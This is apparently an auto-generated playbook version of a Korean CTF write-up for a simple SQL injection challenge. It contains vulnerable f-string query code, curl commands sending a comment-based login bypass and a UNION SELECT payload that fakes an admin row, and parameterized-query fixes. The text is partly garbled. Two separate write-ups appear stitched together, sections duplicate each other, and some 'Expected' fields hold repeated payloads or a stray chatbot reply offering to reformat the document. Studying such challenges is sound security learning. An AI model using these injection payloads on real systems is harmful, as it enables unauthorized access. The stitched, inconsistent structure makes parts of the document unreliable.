# simple sqli

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-83FEB5E5AFDCD76F`
> Repository: korkeep/CTF
> Original path: level1/simple_sqli/README.md
> Source: https://github.com/korkeep/CTF/blob/14176fddd26a19c2e6e1df0c6d245e02762b2aef/level1/simple_sqli/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** CTF
**Difficulty:** 

## Description

문제 설명: userlevel 값으로 DB를 조회한 뒤, 결과의 userid가 'admin'이고 userlevel이 0이면 flag가 출력되는 웹 문제입니다. 실제 admin 계정 여부가 아니라 쿼리 결과값 자체만 검증합니다.

## Concept

문제 설명: userlevel 값으로 DB를 조회한 뒤, 결과의 userid가 'admin'이고 userlevel이 0이면 flag가 출력되는 웹 문제입니다. 실제 admin 계정 여부가 아니라 쿼리 결과값 자체만 검증합니다.

## Objective

Reproduce the documented solution for simple sqli chatgpt and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- SQL Injection 취약점
- Solve 😈
- Solve 😈 (command 2)
- 근본 원인 및 방어법
- SQL Injection 취약점 (UNION-based)

## Tools

curl, python

## Phases

### exploitation: **SQL Injection 취약점**

서버 코드(app.py)에서 사용자 입력값을 검증 없이 f-string으로 SQL 쿼리에 직접 삽입하고 있습니다. userid에 SQL 구문을 주입하면 쿼리 자체를 조작할 수 있어, 비밀번호를 몰라도 인증을 우회할 수 있습니다.

```python
res = query_db(f'select * from users where userid="{userid}" and userpassword="{userpassword}"')
```

### exploitation: Solve 😈

userid: userpassword: (아무 값, 공백도 가능) 결과:

```bash
curl -X POST http://host:port/login \
     -d 'userid=admin" --&userpassword=x'
```

**Expected:** admin" --

### exploitation: Solve 😈 (command 2)

userid: userpassword: (아무 값, 공백도 가능) 결과:

Documented artifact:
hello admin flag is <REDACTED_FLAG>

**Expected:** admin" --

### analysis: 근본 원인 및 방어법

원인: 사용자 입력을 문자열 포매팅으로 쿼리에 직접 삽입 (f-string SQL 구성) 방어법: Parameterized Query(Prepared Statement) 사용 cur = db.execute("select * from users where userid=? and userpassword=?", (userid, userpassword))

**Expected:** 필요하면 CTF 분류 표(문제명/난이도/카테고리) 같은 요소도 추가해서 좀 더 포맷을 맞출 수 있어요. 더 다듬을 부분 있으면 말해줘요.

### exploitation: **SQL Injection 취약점 (UNION-based)**

userlevel 입력값이 검증 없이 쿼리에 삽입됩니다. 로직상 실제 admin row를 조회할 필요 없이, UNION SELECT로 원하는 값을 가진 가짜 row를 직접 만들어 반환시키면 조건을 통과합니다.

```python
res = query_db(f"select * from users where userlevel='{userlevel}'")
...
userid = res[0]
userlevel = res[2]
if userid == 'admin' and userlevel == 0:
    return f'hello {userid} flag is {FLAG}'
```

### exploitation: Solve 😈

userlevel: 결과:

```bash
curl -X POST http://host:port/login \
     -d "userlevel=' UNION SELECT 'admin','x',0 --"
```

**Expected:** ' UNION SELECT 'admin','x',0 --

### exploitation: Solve 😈 (command 2)

userlevel: 결과:

Documented artifact:
hello admin flag is <REDACTED_FLAG>

**Expected:** ' UNION SELECT 'admin','x',0 --

### analysis: 근본 원인 및 방어법

원인: 사용자 입력을 문자열 포매팅으로 쿼리에 직접 삽입 → UNION 기반 임의 데이터 주입 가능 방어법: Parameterized Query 사용 cur = db.execute("select * from users where userlevel=?", (userlevel,))

## Source

- Repository: `korkeep/CTF`
- Path: `level1/simple_sqli/README.md`
- Commit: `14176fddd26a19c2e6e1df0c6d245e02762b2aef`
- URL: https://github.com/korkeep/CTF/blob/14176fddd26a19c2e6e1df0c6d245e02762b2aef/level1/simple_sqli/README.md
- Source: https://github.com/korkeep/CTF/blob/14176fddd26a19c2e6e1df0c6d245e02762b2aef/level1/simple_sqli_chatgpt/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
